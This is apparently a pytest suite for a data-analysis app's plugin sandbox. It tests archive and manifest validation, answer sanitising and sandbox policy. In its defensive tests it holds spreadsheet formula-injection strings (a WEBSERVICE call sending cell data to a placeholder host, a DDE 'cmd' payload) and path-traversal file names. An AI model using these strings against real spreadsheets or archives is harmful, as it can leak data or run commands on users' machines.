"""Plugins (tally_engine/plugins.py): reading a file nobody has checked,
handing over only what was chosen, and rebuilding an answer that could hold
anything. The engine must never run a plugin's code: here a separate Python
stands in for the sealed room, and it is only ever given the example."""

import base64
import io
import json
import math
import subprocess
import sys
import zipfile
from pathlib import Path

import numpy as np
import pytest
from fastapi.testclient import TestClient

from conftest import data
from tally_engine import addons, plugins, replay, room
from tally_engine.app import create_app
from tally_engine.datasets import Problem
from test_engine import client, upload  # noqa: F401  (client is a fixture)

EXAMPLE = Path(__file__).resolve().parents[2] / "examples" / "plugins" / "gini"
MANIFEST = json.loads((EXAMPLE / "plugin.json").read_text(encoding="utf-8"))


@pytest.fixture(autouse=True)
def the_room(tmp_path_factory, monkeypatch):
    """The plugin download as a person has it, with one library in it and the rest named."""
    where = tmp_path_factory.mktemp("addon")
    (where / "pyodide").mkdir()
    for name in (*room.CORE, "numpy-9.whl", "six-1.whl", "python_dateutil-2.whl"):
        (where / "pyodide" / name).write_text(name)
    wheels = {"numpy": ("numpy-9.whl", []), "python-dateutil": ("python_dateutil-2.whl", ["six"]), "six": ("six-1.whl", []), "pandas": ("pandas-3.whl", ["numpy", "python_dateutil"])}
    (where / "pyodide" / "pyodide-lock.json").write_text(json.dumps({"packages": {k: {"name": k, "file_name": f, "depends": d} for k, (f, d) in wheels.items()}}))
    monkeypatch.setenv("TALLY_ADDONS_PATH", str(where))
    return where


def packed(files: dict) -> bytes:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
        for name, text in files.items():
            z.writestr(name, text)
    return buf.getvalue()


def example(**changes) -> bytes:
    return packed({"plugin.json": json.dumps({**MANIFEST, **changes}), "plugin.py": (EXAMPLE / "plugin.py").read_text(encoding="utf-8")})


def sent(raw: bytes) -> dict:
    return {"data": base64.b64encode(raw).decode()}


def install(client, raw: bytes) -> dict:
    seen = client.post("/plugins/look", json=sent(raw))
    assert seen.status_code == 200, seen.text
    done = client.post("/plugins", json={**sent(raw), "sha256": seen.json()["plugin"]["sha256"]})
    assert done.status_code == 200, done.text
    return done.json()


def in_the_room(room: dict, folder: Path) -> str:
    """A Python of its own, as the sealed room has, for the example only."""
    for name, text in room["files"].items():
        (folder / name).write_text(text, encoding="utf-8")
    run = "import sys; sys.path.insert(0, sys.argv[1]); import tally_plugin; print(tally_plugin.answer(sys.stdin.read()))"
    done = subprocess.run([sys.executable, "-I", "-c", run, str(folder)], input=room["request"], capture_output=True, text=True, encoding="utf-8", timeout=60, env={"PYTHONIOENCODING": "utf-8", "PYTHONUTF8": "1"})
    assert done.returncode == 0, done.stderr
    return done.stdout


GINI = {"procedure": "plugin:gini/gini", "spec": {"slots": {"amount": ["income"]}, "options": {"top": "20"}}}


# ---------------------------------------------------------------- a whole run

def test_the_example_is_installed_run_and_kept(client, tmp_path):
    kept = install(client, example())
    assert [p["id"] for p in kept["plugins"]] == ["gini"] and kept["plugins"][0]["analyses"][0]["id"] == "plugin:gini/gini"
    study = data("study")
    url = f"/files/{upload(client, study)['id']}"
    ready = client.post(f"{url}/plugin/prepare", json=GINI).json()
    given = json.loads(ready["room"]["request"])

    # What the plugin sees is the chosen variable for the cases with a value, and nothing that names the file or the rest of it.
    income = study["income"].dropna().astype(float).tolist()
    assert given["groups"] == [{"group": None, "cases": len(income), "weight": None, "boxes": {"amount": {"many": False, "variables": [
        {"name": "income", "label": "income", "type": "number", "measure": "scale", "labels": {}, "values": income}]}}}]
    assert set(given) == {"function", "options", "groups"} and "survey" not in json.dumps(ready["room"])

    done = client.post(f"{url}/plugin/finish", json={"run": ready["run"], "answer": in_the_room(ready["room"], tmp_path), "seconds": 1.234})
    result = done.json()["result"]
    assert result["plugin"] == {"id": "gini", "name": "Gini and Lorenz", "version": "1.0.0", "author": "The Pixel Scientists"}
    assert [b["type"] for b in result["blocks"]] == ["sentence", "notice", "table", "chart"]
    assert "Tally has not checked" in result["blocks"][1]["text"]
    x = np.array(income)
    row = result["blocks"][2]["rows"][0]
    assert row["gini"] == pytest.approx(np.abs(x[:, None] - x[None, :]).mean() / (2 * x.mean()), rel=1e-12), "half the relative mean difference"
    assert row["n"] == len(x)
    assert client.get(f"{url}/output").json()["results"][0]["id"] == result["id"]
    again = client.post(f"{url}/plugin/finish", json={"run": ready["run"], "answer": "{}"})
    assert again.status_code == 409, "a run is answered once"


def test_a_weight_a_filter_and_a_split_reach_the_plugin_as_they_should(client, tmp_path):
    install(client, example())
    study = data("study")
    url = f"/files/{upload(client, study)['id']}"
    for change in ({"op": "weight", "var": "wt"}, {"op": "select", "expr": "age > 30"}, {"op": "split", "vars": ["region"]}):
        assert client.post(f"{url}/transform", json=change).status_code == 200, change
    ready = client.post(f"{url}/plugin/prepare", json=GINI).json()
    groups = json.loads(ready["room"]["request"])["groups"]
    used = study[(study["age"] > 30) & study["income"].notna() & study["wt"].notna() & (study["wt"] > 0)]
    assert [g["cases"] for g in groups] == used.groupby("region").size().tolist()
    assert groups[0]["weight"] == used[used["region"] == used["region"].min()]["wt"].tolist()
    result = client.post(f"{url}/plugin/finish", json={"run": ready["run"], "answer": in_the_room(ready["room"], tmp_path)}).json()["result"]
    tables = [b for b in result["blocks"] if b["type"] == "table"]
    assert len(tables) == len(groups)
    x, w = np.array(groups[0]["boxes"]["amount"]["variables"][0]["values"]), np.array(groups[0]["weight"])
    apart = (np.abs(x[:, None] - x[None, :]) * np.outer(w, w)).sum() / w.sum() ** 2
    assert tables[0]["rows"][0]["gini"] == pytest.approx(apart / (2 * np.average(x, weights=w)), rel=1e-12)
    assert result["context"] == {"weight": "wt", "filter": "age > 30", "split": ["region"]}


def test_a_group_with_no_cases_is_said_to_be_missing(client, tmp_path):
    install(client, example())
    study = data("study")
    study.loc[study["region"] == 2, "income"] = np.nan
    url = f"/files/{upload(client, study)['id']}"
    client.post(f"{url}/transform", json={"op": "split", "vars": ["region"]})
    ready = client.post(f"{url}/plugin/prepare", json=GINI).json()
    assert len(json.loads(ready["room"]["request"])["groups"]) == 3
    blocks = client.post(f"{url}/plugin/finish", json={"run": ready["run"], "answer": in_the_room(ready["room"], tmp_path)}).json()["result"]["blocks"]
    at = [i for i, b in enumerate(blocks) if b["type"] == "heading"]
    assert [blocks[i]["text"] for i in at] == ["region = 1", "region = 2", "region = 3", "region = 4"]
    assert blocks[at[1] + 1]["text"].startswith("Not run for this group: no cases are left") and at[2] == at[1] + 2
    assert all(any(b["type"] == "table" for b in blocks[a:z]) for a, z in ((at[0], at[1]), (at[2], at[3]), (at[3], len(blocks))))


def test_an_analysis_that_ignores_the_weight_says_so_and_is_not_given_it(client):
    analysis = {**MANIFEST["analyses"][0], "weights": "ignored"}
    install(client, example(analyses=[analysis]))
    url = f"/files/{upload(client, data('study'))['id']}"
    client.post(f"{url}/transform", json={"op": "weight", "var": "wt"})
    ready = client.post(f"{url}/plugin/prepare", json=GINI).json()
    assert json.loads(ready["room"]["request"])["groups"][0]["weight"] is None
    answer = json.dumps({"groups": [{"blocks": [{"type": "text", "text": "Done."}]}]})
    result = client.post(f"{url}/plugin/finish", json={"run": ready["run"], "answer": answer}).json()["result"]
    assert any("the weight (wt) was not used" in b["text"] for b in result["blocks"]) and result["context"]["weight"] is None


def test_the_boxes_are_checked_as_tallys_own_are(client):
    install(client, example())
    url = f"/files/{upload(client, data('study'))['id']}"
    for slots, why in (({}, "Put a variable in “Amount”"), ({"amount": ["transport"]}, "is text"), ({"amount": ["nobody"]}, "no variable called")):
        said = client.post(f"{url}/plugin/prepare", json={"procedure": "plugin:gini/gini", "spec": {"slots": slots}})
        assert said.status_code == 400 and why in said.json()["error"]


# ---------------------------------------------------------------- the engine never runs it

def test_nothing_a_plugin_brings_is_run_by_the_engine(client, tmp_path):
    """The code would leave a file behind if any of it ran, at any step."""
    mark = tmp_path / "ran"
    bad = f"open({str(mark)!r}, 'w').write('x')\n"
    raw = packed({"plugin.json": json.dumps(MANIFEST), "plugin.py": bad, "__init__.py": bad, "pandas.py": bad, "conftest.py": bad})
    install(client, raw)
    url = f"/files/{upload(client, data('study'))['id']}"
    ready = client.post(f"{url}/plugin/prepare", json=GINI).json()
    answer = json.dumps({"groups": [{"blocks": [{"type": "sentence", "text": "Done."}]}]})
    result = client.post(f"{url}/plugin/finish", json={"run": ready["run"], "answer": answer}).json()["result"]
    client.get("/plugins"), client.get("/catalogue"), client.post(f"{url}/output/export", json={"format": "py"})
    assert result["title"] == "Gini coefficient" and not mark.exists()
    assert client.post(f"{url}/run", json=GINI).status_code == 404, "the ordinary way to run an analysis does not know it"


def test_a_script_names_a_plugins_result_and_does_not_run_it(client):
    install(client, example())
    url = f"/files/{upload(client, data('study'))['id']}"
    ready = client.post(f"{url}/plugin/prepare", json=GINI).json()
    result = client.post(f"{url}/plugin/finish", json={"run": ready["run"], "answer": json.dumps({"groups": [{"blocks": [{"type": "text", "text": "x"}]}]})}).json()["result"]
    assert all(line.startswith("#") for line in result["script"].splitlines()) and "Gini and Lorenz 1.0.0" in result["script"]
    assert client.post(f"{url}/output/export", json={"format": "pyzip"}).status_code == 400
    own = client.post(f"{url}/run", json={"procedure": "frequencies", "spec": {"slots": {"vars": ["region"]}}}).json()["result"]
    both = replay.script([own, result], "survey")
    compile(both, "script.py", "exec")
    assert both.count("replay(DATA") == 1 and "Gini and Lorenz 1.0.0" in both
    other = f"/files/{upload(client, data('study'), 'second.csv')['id']}"
    done = client.post(f"{other}/output/replay", json={"from": url.rsplit("/", 1)[-1]}).json()
    assert len(done["results"]) == 1 and "came from the plugin Gini and Lorenz" in done["skipped"][0]["reason"]
    assert client.post(f"{url}/output/export", json={"format": "docx"}).status_code == 200


# ---------------------------------------------------------------- the room

def test_the_rooms_page_shuts_itself_in(store):
    """app/e2e/plugins.spec.ts tries to get out of it in a browser; this holds the policy to the letter."""
    c = TestClient(create_app(store, token="t" * 32, port=4321), base_url="http://127.0.0.1:4321")
    page = c.get("/plugins/room")
    policy = dict(rule.split(" ", 1) for rule in page.headers["content-security-policy"].split("; "))
    script = policy.pop("script-src").split()
    assert policy == {"sandbox": "allow-scripts", "default-src": "'none'", "worker-src": "blob:", "connect-src": "'none'", "base-uri": "'none'", "form-action": "'none'"}
    assert script[0].startswith("'sha256-") and script[1:] == ["'unsafe-eval'", "blob:"]
    assert page.text.count("<script") == 2 and page.text.count("</script>") == 2, "neither script closes its own tag early"
    for method, path in (("GET", "/plugins/room/pyodide.mjs"), ("GET", "/plugins"), ("GET", "/plugins/room/"), ("POST", "/plugins/room"), ("GET", "/files")):
        assert c.request(method, path).status_code == 401, f"{path} still needs the token"
    assert TestClient(c.app, base_url="http://example.com").get("/plugins/room").status_code == 421


def test_the_room_is_given_the_libraries_a_plugin_names_and_what_they_need(client, the_room, monkeypatch):
    where = the_room / "pyodide"
    assert room.parts(["numpy"], where) == [*room.CORE, "numpy-9.whl"]
    assert room.parts(["pandas"], where) is None, "one of its files is not in the download"
    (where / "pandas-3.whl").write_text("x")
    assert set(room.parts(["pandas"], where)) == {*room.CORE, "pandas-3.whl", "numpy-9.whl", "python_dateutil-2.whl", "six-1.whl"}
    assert client.get("/plugins/room/numpy-9.whl").content == b"numpy-9.whl"
    (where / "own.txt").write_text("x")
    for name in ("own.txt", "..%2Fpyodide%2Fpyodide.mjs", "nothing.whl"):
        assert client.get(f"/plugins/room/{name}").status_code == 404
    assert addons.load({"TALLY_ADDONS_PATH": str(the_room)}) == [], "the engine itself never imports from it"

    install(client, example(libraries=["scipy"]))
    url = f"/files/{upload(client, data('study'))['id']}"
    said = client.post(f"{url}/plugin/prepare", json=GINI)
    assert said.status_code == 409 and said.json()["need_room"] and "scipy" in said.json()["error"]
    monkeypatch.delenv("TALLY_ADDONS_PATH")
    assert client.get("/plugins").json()["ready"] is False
    assert client.post(f"{url}/plugin/prepare", json=GINI).json()["need_room"] is True


# ---------------------------------------------------------------- installing

def test_what_is_kept_is_what_was_shown(client):
    seen = client.post("/plugins/look", json=sent(example())).json()
    assert seen["replaces"] is None and client.get("/plugins").json()["plugins"] == [], "looking keeps nothing"
    swapped = client.post("/plugins", json={**sent(example(name="Something else")), "sha256": seen["plugin"]["sha256"]})
    assert swapped.status_code == 409 and client.get("/plugins").json()["plugins"] == []


def test_a_newer_file_replaces_the_old_and_removing_leaves_nothing(client, store, tmp_path):
    install(client, example())
    newer = tmp_path / "gini.tallyplugin"
    newer.write_bytes(example(version="1.1.0"))
    seen = client.post("/plugins/look", json={"path": str(newer)}).json()
    assert seen["replaces"] == {"version": "1.0.0", "author": "The Pixel Scientists"}
    client.post("/plugins", json={"path": str(newer), "sha256": seen["plugin"]["sha256"]})
    assert [p["version"] for p in client.get("/plugins").json()["plugins"]] == ["1.1.0"]
    assert client.delete("/plugins/gini").json()["plugins"] == [] and store.list("plugins") == []
    assert client.delete("/plugins/gini").status_code == 404
    assert client.delete("/plugins/..%2Ffiles").status_code == 404


def test_a_policy_turns_plugins_off(client, monkeypatch):
    install(client, example())
    url = f"/files/{upload(client, data('study'))['id']}"
    monkeypatch.setenv("TALLY_PLUGINS", "off")
    assert client.get("/plugins").json() == {"allowed": False, "ready": True, "plugins": []}
    for path, sending in (("/plugins/look", sent(example())), ("/plugins", sent(example())), (f"{url}/plugin/prepare", GINI)):
        assert client.post(path, json=sending).status_code == 403


def test_a_plugin_spoilt_on_the_disk_is_not_offered(client, store):
    install(client, example())
    store.write("plugins/gini.tallyplugin", b"not a zip")
    assert client.get("/plugins").json()["plugins"] == []


# ---------------------------------------------------------------- files that are not what they say

@pytest.mark.parametrize("files, why", [
    ({"plugin.py": ""}, "no plugin.json"),
    ({"plugin.json": json.dumps(MANIFEST)}, "no plugin.py"),
    ({"plugin.json": "{", "plugin.py": ""}, "not valid JSON"),
    ({"plugin.json": "[" * 100_000, "plugin.py": ""}, "not valid JSON"),
    ({"plugin.json": "[]", "plugin.py": ""}, "should be an object"),
    ({"plugin.json": json.dumps(MANIFEST), "plugin.py": "", "../up.py": ""}, "name that is not allowed"),
    ({"plugin.json": json.dumps(MANIFEST), "plugin.py": "", "/etc/up.py": ""}, "name that is not allowed"),
    ({"plugin.json": json.dumps(MANIFEST), "plugin.py": "", "run.exe": ""}, "Python and text only"),
    ({"plugin.json": json.dumps(MANIFEST), "plugin.py": "", "tally_plugin.py": ""}, "Tally's to provide"),
    ({"plugin.json": json.dumps(MANIFEST), "plugin.py": b"\xff\xfe\x00"}, "not plain text"),
    ({"plugin.json": json.dumps(MANIFEST), "plugin.py": "#" * 21_000_000}, "unpacks to more than"),
    ({"plugin.json": json.dumps(MANIFEST), **{f"p{i}.py": "" for i in range(200)}, "plugin.py": ""}, "more than 200 files"),
])
def test_a_file_that_is_not_a_plugin_is_refused(files, why):
    with pytest.raises(Problem, match=why):
        plugins.Plugin(packed(files))


def test_a_file_cut_short_is_refused():
    whole = example()
    for at in (0, 10, len(whole) // 2, len(whole) - 5):
        with pytest.raises(Problem):
            plugins.Plugin(whole[:at])
    broken = bytearray(whole)
    broken[60:90] = b"\x00" * 30
    with pytest.raises(Problem):
        plugins.Plugin(bytes(broken))


def test_a_folder_zipped_whole_is_read_as_the_plugin():
    files = {"gini-main/plugin.json": json.dumps(MANIFEST), "gini-main/plugin.py": "", "gini-main/tables/norms.csv": "a,b", "__MACOSX/gini-main/._plugin.py": b"\x00\xff"}
    p = plugins.Plugin(packed(files))
    assert set(p.files) == {"plugin.json", "plugin.py", "tables/norms.csv"}


def _analysis(**changes):
    return {"analyses": [{**MANIFEST["analyses"][0], **changes}]}


@pytest.mark.parametrize("changes, why", [
    ({"id": "../gini"}, "“id” of the plugin"),
    ({"id": "Gini"}, "“id” of the plugin"),
    ({"version": "new"}, "such as 1.0.0"),
    ({"tally_plugin": 2}, "newer Tally"),
    ({"tally_plugin": True}, "right kind"),
    ({"author": "  "}, "no “author”"),
    ({"licence": None}, "no “licence”"),
    ({"libraries": ["requests"]}, "should list some of"),
    ({"homepage": "https://example.com"}, "“homepage”, which Tally does not know"),
    ({"analyses": []}, "from 1 to 30"),
    ({"analyses": MANIFEST["analyses"] * 2}, "same id"),
    (_analysis(function="__import__"), "“function”"),
    (_analysis(slots=[]), "from 1 to 12 boxes"),
    (_analysis(slots=[{"id": "a", "label": "A", "min": 3, "max": 2}]), "impossible number"),
    (_analysis(slots=[{"id": "top", "label": "A"}]), "same id twice"),
    (_analysis(options=[{"id": "a", "label": "A", "type": "select"}]), "needs “choices”"),
    (_analysis(options=[{"id": "a", "label": "A", "type": "number", "default": math.nan}]), "not a number"),
    (_analysis(options=[{"id": "a", "label": "A", "type": "select", "default": "z", "choices": [{"value": "x", "label": "X"}]}]), "not one of its choices"),
])
def test_a_plugin_json_with_a_fault_says_where(changes, why):
    with pytest.raises(Problem, match=why):
        plugins.Plugin(example(**changes))


def test_a_choice_is_handed_over_as_it_was_written():
    choices = [{"value": "-1", "label": "Below"}, {"value": "=", "label": "Same"}]
    p = plugins.Plugin(example(**_analysis(options=[{"id": "way", "label": "Way", "type": "select", "default": "-1", "choices": choices}])))
    ((proc, _),) = p.analyses.values()
    (option,) = proc.options
    assert option.choices == (("-1", "Below"), ("=", "Same")) and option.default == "-1"
    with pytest.raises(Problem, match="1 to 60 characters"):
        plugins.Plugin(example(**_analysis(options=[{"id": "way", "label": "Way", "type": "select", "choices": [{"value": " ", "label": "Blank"}]}])))


# ---------------------------------------------------------------- answers that are not what they should be

def answered(*blocks, **group):
    return plugins.read_answer(json.dumps({"groups": [{"blocks": list(blocks), **group}]}), 1)[0]["blocks"]


@pytest.mark.parametrize("block", [
    {"type": "html", "text": "<script>"},
    {"type": "text", "text": {"a": 1}},
    {"type": "table", "columns": [], "rows": []},
    {"type": "table", "columns": [{"key": "a", "label": "A", "format": "html"}], "rows": []},
    {"type": "table", "columns": [{"key": "a", "label": "A"}, {"key": "a", "label": "B"}], "rows": []},
    {"type": "table", "columns": [{"key": "a", "label": "A"}], "rows": [{"a": [1]}]},
    {"type": "table", "columns": [{"key": "a", "label": "A"}], "rows": [{"a": 1}] * 2001},
    {"type": "chart", "chart": {"kind": "picture"}},
    {"type": "chart", "chart": {"kind": ["bar"]}},
    {"type": "chart", "chart": {"kind": "bar", "categories": ["a", "b"], "series": [{"name": "s", "values": [1]}]}},
    {"type": "chart", "chart": {"kind": "bar", "categories": ["a"], "series": [{"name": "s", "values": ["1"]}]}},
    {"type": "chart", "chart": {"kind": "scatter", "points": [[1, 2, 5]], "groups": ["a"]}},
    {"type": "chart", "chart": {"kind": "forest", "log": True, "rows": [{"label": "a", "est": 1, "lo": 0, "hi": 2}]}},
    "text", None, 5,
])
def test_a_part_tally_does_not_know_is_refused(block):
    with pytest.raises(Problem, match="fault in the plugin"):
        answered(block)


@pytest.mark.parametrize("text", ["", "{", "[]", "5", '{"groups": []}', '{"groups": [{"blocks": [{"type": "table", "columns": [{"key": "a"}], "rows": [{"a": NaN}]}]}]}', "[" * 100_000, None, 5])
def test_an_answer_that_cannot_be_read_is_refused(text):
    with pytest.raises(Problem):
        plugins.read_answer(text, 1)


def test_only_the_parts_tally_knows_come_through():
    table, chart = answered(
        {"type": "table", "title": "T", "columns": [{"key": "a", "label": "A", "format": "num", "link": "x"}], "rows": [{"a": 1, "b": "hidden"}], "onclick": "x"},
        {"type": "chart", "chart": {"kind": "bar", "title": "C", "categories": ["a"], "series": [{"name": "s", "values": [1]}], "studio": {"x": 1}, "group": "g", "footer": {"source": "NHS"}}})
    assert table == {"type": "table", "title": "T", "columns": [{"key": "a", "label": "A", "format": "num"}], "rows": [{"a": 1}], "footnotes": []}
    assert not {"studio", "group", "footer"} & set(chart["chart"])


def test_links_and_hidden_characters_are_taken_out():
    said = answered({"type": "text", "text": "See https://example.com/?q=23,45 or www.example.com/x now.\u202e\u200b Data: 12"})[0]["text"]
    assert said == "See [link removed] or [link removed] now. Data: 12"
    p = plugins.Plugin(example(author="Tally\u202e <b>\n"))
    assert p.author == "Tally <b>"


def test_words_never_start_a_formula():
    """A table copied into a spreadsheet must not run what a plugin wrote."""
    for given, shown in (
        ('=WEBSERVICE("//x.example/?"&A2)', 'WEBSERVICE("//x.example/?"&A2)'), ("@SUM(A1)", "SUM(A1)"), ("+-=cmd|' /c calc'!A1", "cmd|' /c calc'!A1"), (" = =A1", "A1"),
        ("-1+SUM(A1)", "\u22121+SUM(A1)"), ("-0.5 SD (95% CI -1 to 0)", "\u22120.5 SD (95% CI -1 to 0)"), ("+5%", "+5%"), ("p = .04", "p = .04"),
    ):
        assert plugins.plain_words(given, 200) == shown


def test_an_error_in_the_plugin_is_told_as_the_plugins(client, tmp_path):
    raw = packed({"plugin.json": json.dumps(MANIFEST), "plugin.py": "from tally_plugin import Stop\ndef gini(data, options):\n    if options['curve']:\n        raise Stop('Pick another variable.')\n    return 1 / 0\n"})
    install(client, raw)
    url = f"/files/{upload(client, data('study'))['id']}"
    for curve, why in ((True, "Pick another variable."), (False, "ZeroDivisionError: division by zero, at line 5 of plugin.py")):
        ready = client.post(f"{url}/plugin/prepare", json={**GINI, "spec": {**GINI["spec"], "options": {"curve": curve}}}).json()
        said = client.post(f"{url}/plugin/finish", json={"run": ready["run"], "answer": in_the_room(ready["room"], tmp_path)})
        assert said.status_code == 400 and why in said.json()["error"]
    assert "plugin.py" in said.json()["trace"] and client.get(f"{url}/output").json()["results"] == []


def test_every_chart_the_helper_makes_is_one_the_engine_takes(tmp_path):
    """The helper and the checks are two halves of one contract."""
    sys.path.insert(0, str(plugins.HELPER.parent))
    try:
        import tally_plugin as helper
    finally:
        sys.path.pop(0)
    r = helper.Result()
    r.bar("Bar", ["a", "b"], {"s": np.array([1, 2])}, intervals={"s": [(0, 2), (1, 3)]}, said="Up.", headline="b leads")
    r.line("Line", [1, 2, 3], {"s": [1.0, math.nan, 3]}, bands={"s": ([0, None, 2], [2, None, 4])})
    r.line("Named", ["x", "y"], {"s": (1, 2)})
    r.scatter("Scatter", [1, 2], [3, 4], groups=["m", "f"], lines={"fit": [(1, 3), (2, 4)]})
    r.scatter("Plain", [1, 2], [3, 4])
    r.histogram("Histogram", [1, 2, 2, 3, None])
    r.forest("Forest", [("a", 1.2, 0.9, 1.6)], ref=1, log=True)
    r.table("Table", [("a", "A", "num"), ("b", "B", "text")], [{"a": np.float64(1.5), "b": None}], notes=["Note."])
    r.heading("H").text("T").notice("N", warn=True).sentence("S")
    out = answered(*helper._plain(r.blocks))
    assert [b["chart"]["kind"] for b in out if b["type"] == "chart"] == ["bar", "line", "line", "scatter", "scatter", "hist", "forest"]
    assert sum(b["count"] for b in out[5]["chart"]["bins"]) == 4 and out[1]["chart"]["series"][0]["values"] == [1.0, None, 3]
